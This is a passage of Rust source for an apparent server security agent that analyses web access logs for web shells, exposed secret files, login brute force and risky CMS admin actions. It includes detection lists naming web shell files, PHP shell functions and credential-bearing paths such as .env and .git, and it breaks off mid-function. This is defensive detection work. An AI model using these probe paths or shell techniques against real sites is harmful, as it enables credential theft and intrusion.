//! Access logs of nginx and Apache (plan C2, round 3).
//!
//! The agent analyzes the logs itself and reports only findings – no full logs (data volume,
//! visitor IPs). Detected are:
//! - **Request to a newly created PHP file** (from file monitoring of the last 7 days) → a webshell is being used
//! - **POST to PHP in upload directories**
//! - **Sensitive file served** (200 on `.env`, `.git/`, database dumps, backups, phpinfo …)
//! - **WordPress logins**: failed attempts aggregated per IP, success individually → "brute force → login" chain on server
//! - **Risky backend actions** (package C): new admin users, uploaded/edited code, enabled extensions in WordPress,
//!   Shopware 6, Magento 2 and Nextcloud – from the request line only (no request bodies, no database access)
//!
//! Formats: combined / common, optionally with a leading `vhost:port` (vhost_combined).
use std::collections::HashMap;
use std::io::{Read, Seek, SeekFrom};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use regex::Regex;
use tyrosd_proto::{Detection, LoginEvent, WebStats};

pub mod oss;
mod oss_norm;
pub mod clientip;
pub mod outside;
pub mod servers;
pub mod share;
pub mod stats;
pub mod json;
pub mod admin_sources;

fn now_s() -> i64 {
    SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_secs() as i64).unwrap_or(0)
}

/// Decoys (plan "decoy credentials"): secret address and file name per decoy, set by the agent at startup and after
/// every creation/removal. The secret address is only in the decoy file – whoever requests it has read the file.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct DecoyWeb {
    pub id: u64,
    /// e.g. "/admin-backup-7f3a/" (always with a random part), empty = no secret address
    pub url_path: String,
    /// file name of the decoy file (retrieval via the web = scanner, not an intrusion)
    pub file_name: String,
}

static DECOYS: std::sync::RwLock<Vec<DecoyWeb>> = std::sync::RwLock::new(Vec::new());

/// 0.9.21: the xmlrpc multicall rule (default off, see `Analyzer::xmlrpc_multi`); agent.toml `web_xmlrpc_multicall`
static XMLRPC_MULTI: AtomicBool = AtomicBool::new(false);

pub fn set_xmlrpc_multicall(on: bool) {
    XMLRPC_MULTI.store(on || std::env::var("TYROSD_XMLRPC_MULTICALL").is_ok_and(|v| v == "1"), Ordering::Relaxed);
}

pub fn set_decoys(v: Vec<DecoyWeb>) {
    *DECOYS.write().unwrap_or_else(|e| e.into_inner()) = v;
}

/// Hit of a request on a decoy: (decoy, true = secret address, false = decoy file retrieved)
pub fn decoy_hit(path: &str) -> Option<(DecoyWeb, bool)> {
    let list = DECOYS.read().unwrap_or_else(|e| e.into_inner());
    for d in list.iter() {
        let u = d.url_path.trim_end_matches('/');
        if u.len() >= 8 && (path == u || path.starts_with(&format!("{u}/")) || path.starts_with(&format!("{u}?"))) {
            return Some((d.clone(), true));
        }
    }
    for d in list.iter() {
        if !d.file_name.is_empty() && path.rsplit('/').next() == Some(d.file_name.as_str()) {
            return Some((d.clone(), false));
        }
    }
    None
}

/// A request from the access log.
#[derive(Debug, Clone, PartialEq)]
pub struct Req {
    pub vhost: String,
    pub ip: String,
    pub method: String,
    pub path: String,
    pub query: String,
    pub status: u16,
    pub size: u64,
    pub ua: String,
    /// time of the request from the log line (epoch ms; 0 = not readable)
    pub ts_ms: i64,
}

fn re_line() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        Regex::new(r#"^(?:(\S+):\d+ )?(\S+) \S+ \S+ \[[^\]]+\] "([A-Z]{3,10}) (\S+)(?: [^"]*)?" (\d{3}) (\d+|-)(?: "([^"]*)" "([^"]*)")?"#).unwrap()
    })
}

/// URL decoding (%xx), invalid sequences are left as they are.
fn url_decode(s: &str) -> String {
    decode(s, false)
}

/// URL decoding of a query value in form encoding: additionally `+` → space (0.9.13; browsers, curl
/// `--data-urlencode` and many scanners write spaces as `+`)
fn form_decode(s: &str) -> String {
    decode(s, true)
}

fn decode(s: &str, plus: bool) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if plus && b[i] == b'+' {
            out.push(b' ');
            i += 1;
            continue;
        }
        if b[i] == b'%' && i + 2 < b.len() {
            // %00 is left as is (a null character breaks database/JSON and is an attack pattern anyway)
            if let Some(v) = s.get(i + 1..i + 3).and_then(|h| u8::from_str_radix(h, 16).ok()).filter(|v| *v != 0) {
                out.push(v);
                i += 3;
                continue;
            }
        }
        out.push(b[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Time of a log line in epoch milliseconds: `[10/Oct/2000:13:55:36 -0700]` (nginx `$time_local`, Apache `%t`). 0 = not readable.
/// No time library: days since 1970 from the civil date. The line has a one-second raster.
pub fn log_time_ms(line: &str) -> i64 {
    let Some(a) = line.find(" [") else { return 0 };
    let Some(b) = line[a + 2..].find(']') else { return 0 };
    let t = &line[a + 2..a + 2 + b];
    // 10/Oct/2000:13:55:36 -0700
    let (stamp, zone) = t.split_once(' ').unwrap_or((t, "+0000"));
    let mut it = stamp.split(['/', ':']);
    let (Some(d), Some(mon), Some(y), Some(h), Some(mi), Some(s)) = (it.next(), it.next(), it.next(), it.next(), it.next(), it.next()) else { return 0 };
    let (Ok(d), Ok(y), Ok(h), Ok(mi), Ok(s)) = (d.parse::<i64>(), y.parse::<i64>(), h.parse::<i64>(), mi.parse::<i64>(), s.parse::<i64>()) else { return 0 };
    let Some(m) = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"].iter().position(|x| x.eq_ignore_ascii_case(mon)) else { return 0 };
    if !(1970..=2200).contains(&y) || !(1..=31).contains(&d) || h > 23 || mi > 59 || s > 60 {
        return 0;
    }
    let zb = zone.as_bytes();
    let off = if zb.len() == 5 && (zb[0] == b'+' || zb[0] == b'-') && zb[1..].iter().all(|c| c.is_ascii_digit()) {
        let hh = (zb[1] - b'0') as i64 * 10 + (zb[2] - b'0') as i64;
        let mm = (zb[3] - b'0') as i64 * 10 + (zb[4] - b'0') as i64;
        (hh * 3600 + mm * 60) * if zb[0] == b'-' { -1 } else { 1 }
    } else {
        0
    };
    // days from civil (Howard Hinnant)
    let (mo, yy) = (m as i64 + 1, if m < 2 { y - 1 } else { y });
    let era = yy.div_euclid(400);
    let yoe = yy - era * 400;
    let doy = (153 * (if mo > 2 { mo - 3 } else { mo + 9 }) + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    let days = era * 146_097 + doe - 719_468;
    (days * 86_400 + h * 3600 + mi * 60 + s - off) * 1000
}

pub fn parse_line(line: &str) -> Option<Req> {
    parse_line_x(line).map(|(r, _)| r)
}

/// `parse_line` plus the referer text of the line (None = the format has none). The text is only for the 0.9.21 statistics, which
/// classify it and drop it.
pub fn parse_line_x(line: &str) -> Option<(Req, Option<&str>)> {
    let c = re_line().captures(line)?;
    let target = &c[4];
    let (path, query) = target.split_once('?').unwrap_or((target, ""));
    let req = Req {
        vhost: c.get(1).map(|m| m.as_str().to_string()).unwrap_or_default(),
        ip: c[2].to_string(),
        method: c[3].to_string(),
        path: url_decode(path),
        query: query.chars().take(200).collect(),
        status: c[5].parse().ok()?,
        size: c[6].parse().unwrap_or(0),
        ua: c.get(8).map(|m| m.as_str().chars().take(160).collect()).unwrap_or_default(),
        ts_ms: log_time_ms(line),
    };
    Some((req, c.get(7).map(|m| m.as_str())))
}

/// Does one of the older rules flag this request (besides `attack_pattern`)? Sensitive file, scanner path (also counted in the
/// probing statistics), login attempt (brute force), or a detection the analyzer just produced for it. The trial patterns stay
/// silent then (no double counting, review 2026-12-19 M4).
pub fn legacy_flagged(r: &Req, outs: &[Out]) -> Option<&'static str> {
    if outs.iter().any(|o| matches!(o, Out::Detect(_))) {
        Some("detection")
    } else if sensitive(&r.path).is_some() {
        Some("sensitive")
    } else if scanner_path(&r.path) {
        Some("scanner_path")
    } else if login_attempt(r).is_some() {
        Some("login")
    } else {
        None
    }
}

/// Archive or database dump – a typical way to carry data off through the website (L6, 0.9.4)
pub fn is_archive(p: &str) -> bool {
    let l = p.to_ascii_lowercase();
    [".zip", ".tar", ".tar.gz", ".tgz", ".tar.bz2", ".tar.xz", ".gz", ".7z", ".rar", ".sql", ".sql.gz", ".dump", ".bak"].iter().any(|e| l.ends_with(e))
}

/// Smallest file size for the "response far smaller than the file" check of `web_sensitive_file_served`
const TRUNCATED_MIN_FILE: u64 = 4096;

/// A response counts as a catch-all placeholder only below this many bytes (and below 1 % of the file). Bigger partial
/// answers (aborted downloads of a dump, a few ten kB are enough to leak credentials) stay a real hit.
const PLACEHOLDER_MAX_BYTES: u64 = 1024;

/// at least this many bytes served count as a real download of an archive
pub const ARCHIVE_MIN_BYTES: u64 = 1024 * 1024;

/// Catch-all detection (0.9.20): answers of 200 with (almost) the same size for at least this many different probe addresses
/// (the website's home page counts for two) are the application's one fallback page, not the sensitive file.
const CATCHALL_VOTES: usize = 3;
/// Window in which the evidence of a cluster is valid, and the largest page that can be a catch-all page
const CATCHALL_WINDOW: Duration = Duration::from_secs(3600);
/// 0.9.22: the catch-all hint of one website is repeated at most this often
const CATCHALL_HINT_EVERY: Duration = Duration::from_secs(24 * 3600);
const CATCHALL_MAX_BYTES: u64 = 128 * 1024;

/// Equally sized answers (+-64 bytes) of one website: distinct probe addresses (hashes, at most 8) and whether the home page
/// answered with that size
struct CatchCluster {
    size: u64,
    paths: Vec<u64>,
    home: bool,
    last: Instant,
}

/// Address that scanners probe (sensitive file, admin/debug tool, installer)
fn probe_like(p: &str) -> bool {
    sensitive(p).is_some() || scanner_path(p) || exposed_tool(p).is_some() || installer_path(p)
}

fn is_php(p: &str) -> bool {
    let l = p.to_ascii_lowercase();
    [".php", ".phtml", ".phar", ".php5", ".php7", ".pht"].iter().any(|e| l.ends_with(e))
}

/// Files that should never be served publicly (status 200 with content = data leak).
pub fn sensitive(path: &str) -> Option<&'static str> {
    let l = path.to_ascii_lowercase();
    let name = l.rsplit('/').next().unwrap_or("");
    if name == ".env" || name.starts_with(".env.") {
        return Some("Environment file with credentials (.env)");
    }
    // copy of the environment file under another name (`env.txt`, `env-sicherung.txt`, `env_backup`, `env.production`):
    // Laravel, Symfony and Shopware keep their secrets in `.env`; a copy in the webroot is as bad as the file itself. Not
    // `env.js`/`env.php` (public front-end settings, Magento configuration) and not names such as `environment.txt`.
    if let Some(rest) = name.trim_start_matches('.').strip_prefix("env").filter(|r| !r.is_empty() && r.starts_with(['.', '-', '_'])) {
        let ext = rest.rsplit_once('.').map(|(_, e)| e).unwrap_or("");
        let word = ["backup", "sicherung", "kopie", "copy", "old", "bak"].iter().any(|w| rest.contains(w));
        let kind = ["txt", "bak", "old", "orig", "save", "backup", "swp", "1", "local", "production", "prod", "staging", "dev", "copy"].contains(&ext);
        if (kind || word) && !["js", "mjs", "json", "php", "css", "html"].contains(&ext) {
            return Some("Environment file with credentials (.env)");
        }
    }
    if l.contains("/.git/") || l.ends_with("/.git") {
        return Some("Git directory (source code, credentials)");
    }
    if l.contains("/.svn/") || name == ".htpasswd" || name == ".htaccess.bak" {
        return Some("Version control or password file");
    }
    if [".sql", ".sql.gz", ".sql.zip", ".sql.bz2", ".dump"].iter().any(|e| name.ends_with(e)) {
        return Some("Database dump");
    }
    if ["wp-config", "config", "configuration", "env.php", "settings.php", "localsettings.php", "parameters", "localconfiguration", "additionalconfiguration", "settings.local", "services.yml"].iter().any(|b| name.starts_with(b))
        && [".bak", ".old", ".orig", ".save", ".swp", "~", ".txt", ".backup", ".1"].iter().any(|e| name.ends_with(e))
    {
        return Some("Backup copy of a configuration file");
    }
    if ["backup.zip", "backup.tar.gz", "backup.tgz", "site.zip", "www.zip", "htdocs.zip", "public_html.zip", "backup.sql"].contains(&name) {
        return Some("Full backup");
    }
    if ["phpinfo.php", "info.php", "php_info.php"].contains(&name) {
        return Some("phpinfo() (server details)");
    }
    if l == "/server-status" || l == "/server-info" {
        return Some("Apache status page");
    }
    None
}

/// Only dump and archive addresses (`.sql`, `.sql.gz`, `.dump`, `backup.zip`, …) can be a catch-all placeholder: a few
/// bytes of such a file are worthless. Small, highly sensitive files (`.env`, `.git/config`, `wp-config.php.bak`, `.htpasswd`)
/// leak even with a few served bytes, so they are always a hit (review 2 F9).
fn placeholder_candidate(path: &str) -> bool {
    matches!(sensitive(path), Some("Database dump" | "Full backup"))
}

fn in_upload_dir(p: &str) -> bool {
    let l = p.to_ascii_lowercase();
    ["/uploads/", "/upload/", "/images/", "/media/", "/files/", "/tmp/", "/cache/", "/assets/"].iter().any(|d| l.contains(d))
}

/// How young the file behind a POST to a PHP address in an upload folder must be (modification time) to keep "high" although
/// the agent did not see it being created (older web shell, git deploy, file events missed). Review M1 (0.9.20).
const UPLOAD_PHP_YOUNG_DAYS: u64 = 14;

/// Names that scream "web shell" (stem of the file name, split at non-alphanumerics, lower case). Words that legitimate scripts use too
/// (`upload`, `uploader`, `cmd`, `eval`, `adminer`, `filemanager`, `mini`, `hack`) are NOT here: they count only together with
/// suspicious content (see `php_content_hint`).
const SHELL_WORDS: &[&str] = &["shell", "c99", "r57", "wso", "b374k", "webshell", "backdoor", "alfa", "indoxploit", "bypass", "exploit"];

/// A PHP file in an upload/cache/tmp folder with a name or ending that no plugin uses: odd ending (`.phtml`, `.phar`, `.pht`, `.php5`,
/// `.php7`), double ending (`image.jpg.php`), hidden file, very short name (`a.php`, `1.php`) or a known shell word. A long hex name
/// or a word like `upload` is only a weak hint (`weak_php_name`) and decides nothing alone.
pub fn unusual_php_name(url_path: &str) -> Option<&'static str> {
    let l = url_path.to_ascii_lowercase();
    let name = l.rsplit('/').next().unwrap_or("");
    if [".phtml", ".phar", ".php5", ".php7", ".pht"].iter().any(|e| name.ends_with(e)) {
        return Some("odd_ending");
    }
    let stem = name.strip_suffix(".php").unwrap_or(name);
    if name.starts_with('.') {
        return Some("hidden");
    }
    if [".jpg", ".jpeg", ".png", ".gif", ".ico", ".txt", ".pdf", ".zip", ".css", ".js"].iter().any(|e| stem.ends_with(e)) {
        return Some("double_ending");
    }
    if stem.len() <= 2 {
        return Some("short_name");
    }
    let words: Vec<&str> = stem.split(|c: char| !c.is_ascii_alphanumeric()).collect();
    if words.iter().any(|w| SHELL_WORDS.contains(w)) {
        return Some("shell_word");
    }
    None
}

/// Names that fit a web shell as well as a legitimate script (hex string, `upload`, `cmd` ...): only a hint
pub fn weak_php_name(url_path: &str) -> bool {
    let l = url_path.to_ascii_lowercase();
    let stem = l.rsplit('/').next().unwrap_or("").trim_end_matches(".php").to_string();
    (stem.len() >= 8 && stem.chars().all(|c| c.is_ascii_hexdigit()))
        || stem.split(|c: char| !c.is_ascii_alphanumeric()).any(|w| ["cmd", "eval", "upload", "uploader", "adminer", "filemanager", "mini", "hack"].contains(&w))
}

/// PHP calls that web shells are made of; looked for in the first `CONTENT_PEEK` bytes of the file (case-insensitive, followed by `(`,
/// not part of a longer name or a method call). Plugin scripts hardly ever contain them in their head.
const SHELL_CALLS: &[&str] = &["eval", "assert", "base64_decode", "gzinflate", "gzuncompress", "str_rot13", "system", "passthru", "shell_exec", "proc_open", "popen", "exec", "create_function"];
const CONTENT_PEEK: usize = 4096;

/// Looks at the head of a regular file (read only, at most `CONTENT_PEEK` bytes, never blocks on a special file) and names the first call of
/// `SHELL_CALLS` it finds. Limit: a shell whose first 4 KiB are clean (long header comment, payload behind it) is not found.
pub fn php_content_hint(path: &std::path::Path) -> Option<&'static str> {
    use std::io::Read;
    use std::os::unix::fs::OpenOptionsExt;
    let f = std::fs::OpenOptions::new().read(true).custom_flags(libc::O_NONBLOCK).open(path).ok()?;
    if !f.metadata().ok()?.is_file() {
        return None;
    }
    let mut buf = Vec::with_capacity(CONTENT_PEEK);
    f.take(CONTENT_PEEK as u64).read_to_end(&mut buf).ok()?;
    buf.make_ascii_lowercase();
    for call in SHELL_CALLS {
        let c = call.as_bytes();
        let mut from = 0;
        while let Some(pos) = buf[from..].windows(c.len()).position(|w| w == c) {
            let at = from + pos;
            from = at + 1;
            let before = if at == 0 { b' ' } else { buf[at - 1] };
            if before.is_ascii_alphanumeric() || before == b'_' || before == b'>' || before == b':' || before == b'$' {
                continue;
            }
            let mut k = at + c.len();
            while k < buf.len() && (buf[k] == b' ' || buf[k] == b'\t') {
                k += 1;
            }
            if k < buf.len() && buf[k] == b'(' {
                return Some(call);
            }
        }
    }
    None
}

/// Judgement of a POST to a PHP file in an upload folder that the agent has not seen being created: `(keep_high, why)`.
/// High stays for a strong unusual name, for a young file (modification time within `UPLOAD_PHP_YOUNG_DAYS`), for a head with shell
/// calls and wherever the file cannot be looked at (unknown webroot, file not found under any root). Only an old file with an
/// ordinary name and a clean head is "medium". The modification time is the attacker's to set (`touch -d`): it only ever ADDS a reason
/// for "high", the content check does not depend on it.
fn upload_php_judgement(roots: &[String], url_path: &str) -> (bool, String) {
    if let Some(w) = unusual_php_name(url_path) {
        return (true, w.to_string());
    }
    if roots.is_empty() {
        return (true, "webroot_unknown".into());
    }
    let rel = url_path.trim_start_matches('/');
    if rel.split('/').any(|c| c == ".." || c == ".") {
        return (true, "path_unclear".into());
    }
    for r in roots.iter().take(50) {
        let p = std::path::Path::new(r).join(rel);
        if let Ok(m) = std::fs::metadata(&p) {
            if m.is_file() {
                if let Some(call) = php_content_hint(&p) {
                    return (true, format!("content_{call}"));
                }
                let age = m.modified().ok().and_then(|t| t.elapsed().ok()).map(|d| d.as_secs());
                return match age {
                    Some(a) if a >= UPLOAD_PHP_YOUNG_DAYS * 86400 => (false, format!("old_file_{}d{}", a / 86400, if weak_php_name(url_path) { "_weak_name_clean_head" } else { "_clean_head" })),
                    Some(a) => (true, format!("young_file_{}d", a / 86400)),
                    None => (true, "mtime_unknown".into()),
                };
            }
        }
    }
    (true, "file_not_found".into())
}

/// Newly created PHP files from file monitoring (path → (time, creating process)), 7 days.
#[derive(Default)]
pub struct RecentPhp {
    files: Mutex<HashMap<String, (i64, String)>>,
    /// new PHP files outside upload/cache/tmp folders per 10 minutes (bucket = time / 600): many at once = update or deploy
    waves: Mutex<HashMap<i64, u32>>,
}

/// Names that every update, plugin and deploy recreates: a request for them is a visitor, not a web shell.
/// (0.9.20, review N1: a GET on `/wp-login.php` after a core update was rated "new PHP file requested".)
fn standard_php(url_path: &str) -> bool {
    let l = url_path.to_ascii_lowercase();
    let name = l.rsplit('/').next().unwrap_or("");
    ["index.php", "wp-login.php", "wp-cron.php", "xmlrpc.php", "wp-load.php", "wp-blog-header.php", "wp-settings.php", "wp-signup.php", "wp-activate.php", "wp-comments-post.php", "wp-links-opml.php", "wp-mail.php", "wp-trackback.php", "app.php", "app_dev.php", "front.php", "cron.php", "admin.php", "install.php", "upgrade.php", "update.php", "console.php", "server.php", "artisan", "autoload.php"].contains(&name)
        || l.starts_with("/wp-admin/")
        || l.starts_with("/wp-includes/")
        || l.starts_with("/administrator/")
        || l.starts_with("/core/")
        || l.starts_with("/vendor/")
}

/// New files of one 10-minute window (and the neighbours) from which on it counts as an update/deploy, not a single drop.
const MASS_MIN: u32 = 20;

impl RecentPhp {
    pub const KEEP_S: i64 = 7 * 86400;

    /// Record a file event (created/renamed PHP files and archives/dumps in web directories)
    pub fn note(&self, path: &str, comm: &str) {
        if !(is_php(path) || is_archive(path)) || !(path.starts_with("/var/www/") || path.starts_with("/srv/") || path.starts_with("/home/")) {
            return;
        }
        let mut f = self.files.lock().unwrap_or_else(|e| e.into_inner());
        if f.len() >= 20_000 {
            let cut = now_s() - Self::KEEP_S;
            f.retain(|_, (t, _)| *t > cut);
            if f.len() >= 20_000 {
                return; // e.g. large deploys without a marker – limit memory
            }
        }
        let now = now_s();
        if f.insert(path.to_string(), (now, comm.to_string())).is_none() && !in_upload_dir(path) {
            let mut w = self.waves.lock().unwrap_or_else(|e| e.into_inner());
            *w.entry(now / 600).or_insert(0) += 1;
            if w.len() > 1100 {
                let old = (now - Self::KEEP_S) / 600;
                w.retain(|b, _| *b >= old);
            }
        }
    }

    /// Were many PHP files created around this time (outside upload folders)? Then it is an update or deploy.
    fn mass_change(&self, t: i64) -> bool {
        let w = self.waves.lock().unwrap_or_else(|e| e.into_inner());
        let b = t / 600;
        (b - 1..=b + 1).map(|k| w.get(&k).copied().unwrap_or(0)).sum::<u32>() >= MASS_MIN
    }

    /// Does the URL path match a newly created file? 0.9.20 (review N1): only the exact path counts - webroot + URL path
    /// (with unknown webroots only the end of the file path, but then never for standard names). Standard names
    /// (`index.php`, `wp-login.php`, `wp-admin/*.php` …) created together with many other files (update, deploy) are no new file;
    /// upload, cache and tmp folders stay sharp in every case.
    pub fn find(&self, url_path: &str, roots: &[String]) -> Option<(String, i64, String)> {
        if !(is_php(url_path) || is_archive(url_path)) || url_path.len() < 5 || !url_path.starts_with('/') || url_path.contains("..") {
            return None;
        }
        let cut = now_s() - Self::KEEP_S;
        let std_name = standard_php(url_path);
        let hit = {
            let f = self.files.lock().unwrap_or_else(|e| e.into_inner());
            f.iter()
                .filter(|(p, (t, _))| {
                    *t > cut
                        && if roots.is_empty() {
                            p.ends_with(url_path) && !(std_name && !in_upload_dir(p))
                        } else {
                            roots.iter().any(|r| p.len() == r.trim_end_matches('/').len() + url_path.len() && p.starts_with(r.trim_end_matches('/')) && p.ends_with(url_path))
                        }
                })
                .max_by_key(|(_, (t, _))| *t)
                .map(|(p, (t, c))| (p.clone(), *t, c.clone()))
        };
        let (p, t, c) = hit?;
        if std_name && !in_upload_dir(&p) && self.mass_change(t) {
            return None;
        }
        Some((p, t, c))
    }

    pub fn save(&self, path: &str) {
        let cut = now_s() - Self::KEEP_S;
        let f = self.files.lock().unwrap_or_else(|e| e.into_inner());
        let v: Vec<_> = f.iter().filter(|(_, (t, _))| *t > cut).map(|(p, (t, c))| serde_json::json!([p, t, c])).collect();
        let _ = std::fs::write(path, serde_json::Value::Array(v).to_string());
    }

    pub fn load(&self, path: &str) {
        let Ok(s) = std::fs::read_to_string(path) else { return };
        let Ok(serde_json::Value::Array(v)) = serde_json::from_str(&s) else { return };
        let mut f = self.files.lock().unwrap_or_else(|e| e.into_inner());
        for e in v {
            if let (Some(p), Some(t), Some(c)) = (e[0].as_str(), e[1].as_i64(), e[2].as_str()) {
                if f.insert(p.to_string(), (t, c.to_string())).is_none() && !in_upload_dir(p) {
                    *self.waves.lock().unwrap_or_else(|e| e.into_inner()).entry(t / 600).or_insert(0) += 1;
                }
            }
        }
    }
}

/// Result of evaluating a line.
#[derive(Debug)]
pub enum Out {
    Detect(Detection),
    Login(LoginEvent),
    /// 0.9.21: web traffic of one closed 5-minute bucket (`stats`)
    Stats(WebStats),
}

/// Evaluation across all logs (failed attempts per IP, deduplication, limiting).
pub struct Analyzer {
    recent: Arc<RecentPhp>,
    /// Webroots from the web server configuration; empty = unknown (then no check is done)
    pub roots: Vec<String>,
    /// Webroot → domain(s) from `server_name`/`ServerName` or the Plesk directory name
    pub sites: HashMap<String, String>,
    logins: tyrosd_source_auth::Aggregator,
    seen: HashMap<String, Instant>,
    budget: (Instant, u32),
    /// Probing by scanners (IP → counts per path), reported every 10 min as statistics
    probes: HashMap<String, Probe>,
    probes_since: Instant,
    /// an IP reached `PROBES_URGENT` or made an attack attempt → send the statistics soon (at most every `PROBES_EARLY`)
    probes_urgent: bool,
    /// an unambiguous attack attempt (B8) → send at once (at most every `PROBES_SURE`)
    probes_sure: bool,
    /// Apache modules for /server-status and /server-info loaded? (status, info)
    pub handlers: (bool, bool),
    /// per website: sizes of the fallback page served with 200 for non-existent addresses
    fallback: HashMap<String, Vec<u64>>,
    /// 0.9.20: catch-all detection from the log alone (per website or log file)
    catchall: HashMap<String, Vec<CatchCluster>>,
    /// 0.9.22: last time the catch-all hint was sent per website (once per day instead of once per hour)
    catchall_sent: HashMap<String, Instant>,
    /// Sizes of 302 responses to requests other than the login, per website/log ("redirects everything", e.g. plugins
    /// that hide wp-login.php – real case: a website answers everything with 302 → /)
    redirects: HashMap<String, Vec<u64>>,
    /// failed logins per IP (count, since) – a backend action right after a brute-force wave is rated higher
    fails: HashMap<String, (u32, Instant)>,
    /// WordPress login that looks successful (302 without page) – confirmed only when the same IP then loads
    /// /wp-admin with 200 within `WP_CONFIRM`; otherwise it counts as an attempt (data check 29.11.2026: redirect
    /// plugins answer POST /wp-login.php with a short 302 on sites without WordPress)
    pending_wp: HashMap<String, (Instant, LoginEvent)>,
    /// Login brute force (0.9.17): per IP the weighted attempts on login addresses in the current window, and whether the
    /// IP was already reported in it. At most `BF_MAX_IPS` entries – a flood from outside never grows memory.
    bf: HashMap<String, (Instant, u32, bool)>,
    /// addresses with a successful WordPress login or xmlrpc answers other than the fault size (review N6): their small answers never count as failed logins
    legit: HashMap<String, Instant>,
    /// 0.9.21: addresses with a CONFIRMED WordPress login (not those that only got other xmlrpc answers): never counted by the multicall rule
    legit_login: HashMap<String, Instant>,
    /// 0.9.21 (xmlrpc multicall rule, off by default): per address (window start, answers of mid size, a 401/403 was seen)
    xml_multi: HashMap<String, (Instant, u32, bool)>,
    /// 0.9.21: known admin sources per website (opened at the first admin request; `None` = not yet or switched off)
    admin: Option<admin_sources::AdminSources>,
}

/// Probing requests of one IP after which the statistics go out early (default threshold of the measure "web scanner")
const PROBES_URGENT: u32 = 50;
/// Early statistics at most this often (comparison run 05.12.2026: scanner block came only up to 10 min after the scan)
const PROBES_EARLY: Duration = Duration::from_secs(15);
/// After an unambiguous attack attempt (B8, 0.9.15) the statistics go out at once – at most this often
const PROBES_SURE: Duration = Duration::from_secs(2);

/// Probing of one IP within the statistics window
#[derive(Default)]
struct Probe {
    n: u32,
    /// unambiguous attack attempts (B8)
    sure: u32,
    /// all requests with an attack pattern in this window (m1_att; `paths` keeps only 20 and the statistics send 8 of them)
    att: u32,
    paths: HashMap<String, PathStat>,
}

/// One probed path: count, responses (B7, 0.9.15: status codes and the size range the web server answered with – an
/// injection answered with 200 and an unusual size differs from one answered with 403), unambiguous attack (B8)
#[derive(Default)]
struct PathStat {
    n: u32,
    /// (status, count), at most 6 different
    status: Vec<(u16, u32)>,
    /// smallest and largest response in bytes
    bytes: Option<(u64, u64)>,
    sure: bool,
    /// answered request to a web installer (`/core/install.php`): the central server decides whether that is a break-in
    inst: bool,
    /// login brute force of this IP on this address (0.9.17, `note_login_attempt`): kept among the paths sent
    bf: bool,
}

impl PathStat {
    fn note(&mut self, r: &Req, sure: bool) {
        self.n += 1;
        self.sure |= sure;
        if let Some(e) = self.status.iter_mut().find(|(s, _)| *s == r.status) {
            e.1 += 1;
        } else if self.status.len() < 6 {
            self.status.push((r.status, 1));
        }
        self.bytes = Some(match self.bytes {
            Some((lo, hi)) => (lo.min(r.size), hi.max(r.size)),
            None => (r.size, r.size),
        });
    }

    fn json(&self) -> serde_json::Value {
        let st: serde_json::Map<String, serde_json::Value> = self.status.iter().map(|(s, n)| (s.to_string(), (*n).into())).collect();
        let mut v = serde_json::json!({ "st": st });
        if let Some((lo, hi)) = self.bytes {
            v["b"] = serde_json::json!([lo, hi]);
        }
        if self.sure {
            v["sure"] = true.into();
        }
        if self.inst {
            v["inst"] = true.into();
        }
        v
    }
}

/// Time window in which a WordPress login must be followed by a /wp-admin page
const WP_CONFIRM: Duration = Duration::from_secs(120);

/// Does Apache load mod_status / mod_info? Without an Apache configuration (e.g. nginx only) neither page exists.
pub fn apache_handlers() -> (bool, bool) {
    let mut h = (false, false);
    for d in ["/etc/apache2/mods-enabled", "/etc/httpd/conf.modules.d", "/etc/httpd/conf", "/etc/httpd/conf.d"] {
        let Ok(rd) = std::fs::read_dir(d) else { continue };
        for e in rd.flatten() {
            let s = std::fs::read_to_string(e.path()).unwrap_or_default();
            for l in s.lines().map(str::trim).filter(|l| !l.starts_with('#')) {
                h.0 |= l.contains("LoadModule status_module");
                h.1 |= l.contains("LoadModule info_module");
            }
        }
    }
    h
}

/// Web installer of a CMS (Drupal `/core/install.php`, Drupal 7 `/install.php`, `…/install.php` in general). Installers of
/// other well-known software are left out (WordPress `/wp-admin/install.php`, Joomla `/installation/`, phpMyAdmin).
pub fn installer_path(path: &str) -> bool {
    let l = path.split('?').next().unwrap_or("").to_ascii_lowercase();
    (l.ends_with("/core/install.php") || l.ends_with("/install.php"))
        && !["/wp-admin/", "/administrator/", "/installation/", "/phpmyadmin/"].iter().any(|x| l.contains(x))
}

/// Login brute force (0.9.17): attempts of one IP on login addresses within `BF_WINDOW` from which the IP is reported
const BF_MIN: u32 = 15;
const BF_WINDOW: Duration = Duration::from_secs(120);
/// IPs tracked at the same time (a flood from outside never grows the memory beyond this)
const BF_MAX_IPS: usize = 2000;
/// A `system.multicall` with many passwords is one request: its answer (one fault entry per password) is far bigger than
/// the answer to a normal call – such an answer counts as a whole series
const BF_XMLRPC_BIG: u64 = 8000;
/// Review N6: the answer to ONE wrong login via `wp.getUsersBlogs` is HTTP 200 with a small fault XML (about 380-450 bytes, other
/// languages and WordPress versions a bit more or less). Answers of this size count as a failed attempt - but never for an address that
/// got a different xmlrpc answer (an app or Jetpack: successful calls have other sizes) or a confirmed WordPress login before.
const BF_XMLRPC_FAULT: std::ops::RangeInclusive<u64> = 300..=600;

/// Login address of a well-known application (path table, only method, path, status and size from the access log – no
/// request bodies, no passwords). `Some(weight)` for a request that looks like a login attempt: a POST to the login form or
/// token address of WordPress (`wp-login.php`, `xmlrpc.php`), Shopware (`/api/oauth/token`, `/account/login`), Nextcloud and
/// Laravel (`/login`), Drupal (`/user/login`), TYPO3 (`/typo3/login`), Joomla (`/administrator`), Magento (`/admin`, REST
/// token); for Nextcloud also a refused (401, throttled 429) request to `/remote.php/` or `/ocs/`. Addresses that do not exist (404) and
/// requests for the form (GET) do not count.
pub fn login_attempt(r: &Req) -> Option<u32> {
    if matches!(r.status, 404 | 410) {
        return None;
    }
    let l = r.path.to_ascii_lowercase();
